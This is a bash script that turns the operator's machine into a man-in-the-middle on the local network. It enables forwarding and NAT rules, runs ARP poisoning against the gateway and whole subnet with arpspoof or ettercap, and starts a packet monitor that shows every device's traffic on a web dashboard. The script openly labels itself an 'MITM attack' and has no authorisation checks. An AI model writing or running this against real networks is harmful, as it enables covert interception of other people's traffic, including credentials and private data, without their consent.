#!/bin/bash
# Complete Network Monitor - Captures ALL packets from entire network
# This script ensures MITM is active to see all devices

echo "╔════════════════════════════════════════════════════════════════╗"
echo "║        COMPLETE NETWORK MONITOR - FULL CAPTURE MODE           ║"
echo "╚════════════════════════════════════════════════════════════════╝"
echo ""

# Check if running as root
if [ "$EUID" -ne 0 ]; then 
    echo "❌ Must run with sudo"
    echo "   Run: sudo ./start_complete_monitor.sh"
    exit 1
fi

INTERFACE="${1:-wlan0}"
echo "🔧 Network Interface: $INTERFACE"
echo ""

# Get gateway
GATEWAY=$(ip route | grep default | awk '{print $3}')
echo "🌐 Gateway/Router: $GATEWAY"
# Subnet of the capture interface (override with SUBNET=x.x.x.x/yy)
SUBNET="${SUBNET:-$(ip -o -f inet addr show "$INTERFACE" | awk '{print $4}' | head -n1)}"
PORT="${PORT:-9000}"
echo "🧭 Subnet: ${SUBNET:-unknown}"
echo ""

# Enable IP forwarding
echo "📡 Enabling IP forwarding..."
sysctl -w net.ipv4.ip_forward=1 > /dev/null 2>&1
echo 1 > /proc/sys/net/ipv4/ip_forward

# Setup iptables for proper forwarding
echo "🔧 Setting up iptables forwarding rules..."
iptables -F FORWARD 2>/dev/null
iptables -A FORWARD -i $INTERFACE -o $INTERFACE -j ACCEPT
iptables -t nat -A POSTROUTING -o $INTERFACE -j MASQUERADE 2>/dev/null

echo "✅ IP forwarding enabled"
echo ""

# Start MITM attack with proper forwarding
echo "🕵️  Starting MITM attack (ARP poisoning)..."
echo "   This allows capturing ALL network traffic"

# Use arpspoof instead of ettercap (more reliable forwarding)
# First check if arpspoof is available
if command -v arpspoof &> /dev/null; then
    # Spoof gateway to all hosts
    if [ -n "$SUBNET" ]; then
        arpspoof -i $INTERFACE -t $GATEWAY -r "$SUBNET" > /tmp/arpspoof.log 2>&1 &
    else
        arpspoof -i $INTERFACE $GATEWAY > /tmp/arpspoof.log 2>&1 &
    fi
    MITM_PID=$!
    MITM_TYPE="arpspoof"
else
    # Fall back to ettercap with oneway mode (less disruptive)
    ettercap -T -q -i $INTERFACE -M arp:oneway /$GATEWAY// /// > /tmp/ettercap.log 2>&1 &
    MITM_PID=$!
    MITM_TYPE="ettercap"
fi

sleep 3

if ps -p $MITM_PID > /dev/null; then
    echo "✅ MITM attack active using $MITM_TYPE (PID: $MITM_PID)"
else
    echo "⚠️  MITM attack failed - running in passive mode only"
    echo "   You'll see your own traffic + broadcast traffic"
    MITM_PID=""
fi
echo ""

# Start Advanced Monitor
echo "🔍 Starting Advanced Packet Monitor..."
python3 advanced_packet_monitor.py -i $INTERFACE -p "$PORT" > /tmp/advanced_monitor.log 2>&1 &
MONITOR_PID=$!
sleep 3

if ps -p $MONITOR_PID > /dev/null; then
    echo "✅ Advanced Monitor running (PID: $MONITOR_PID)"
else
    echo "❌ Failed to start monitor"
    [ -n "$MITM_PID" ] && kill $MITM_PID 2>/dev/null
    exit 1
fi
echo ""

echo "╔════════════════════════════════════════════════════════════════╗"
echo "║                    🎉 SYSTEM READY 🎉                          ║"
echo "╚════════════════════════════════════════════════════════════════╝"
echo ""
echo "📊 Open your browser to:"
echo "   → http://localhost:$PORT"
echo ""
echo "🔍 What you'll see:"
echo "   ✓ ALL packets from ALL devices on your network"
echo "   ✓ Real-time live capture (updates every 2 seconds)"
echo "   ✓ Complete packet details with hex dumps"
echo "   ✓ Security alerts"
echo "   ✓ Bandwidth monitoring"
echo "   ✓ Connection tracking"
echo ""
echo "📱 Monitored devices:"
echo "   ✓ Windows PCs"
echo "   ✓ iPhones/iPads"
echo "   ✓ Android devices"
echo "   ✓ ALL network devices"
echo ""
echo "⚠️  MITM Attack Active:"
echo "   • Your machine is intercepting ALL network traffic"
echo "   • All devices route through your computer"
echo "   • You can see EVERYTHING on the network"
echo ""
echo "🛑 To stop:"
echo "   Press Ctrl+C or run: sudo pkill -f ettercap; sudo pkill -f advanced_packet"
echo ""
echo "════════════════════════════════════════════════════════════════"
echo ""

# Cleanup function
cleanup() {
    echo ""
    echo "🛑 Stopping services..."
    [ -n "$MITM_PID" ] && kill $MITM_PID 2>/dev/null
    kill $MONITOR_PID 2>/dev/null
    kill $IPFORWARD_PID 2>/dev/null
    # Clean up iptables rules
    iptables -F FORWARD 2>/dev/null
    iptables -t nat -F POSTROUTING 2>/dev/null
    # Restore normal networking
    sysctl -w net.ipv4.ip_forward=0 > /dev/null 2>&1
    echo "✅ Cleanup complete - network restored to normal"
    exit 0
}

# Keep IP forwarding enabled in background
(
    while true; do
        echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
        sleep 5
    done
) &
IPFORWARD_PID=$!

trap cleanup SIGINT SIGTERM

# Keep script running
echo "📡 Monitoring... (Press Ctrl+C to stop)"
echo ""
tail -f /tmp/advanced_monitor.log
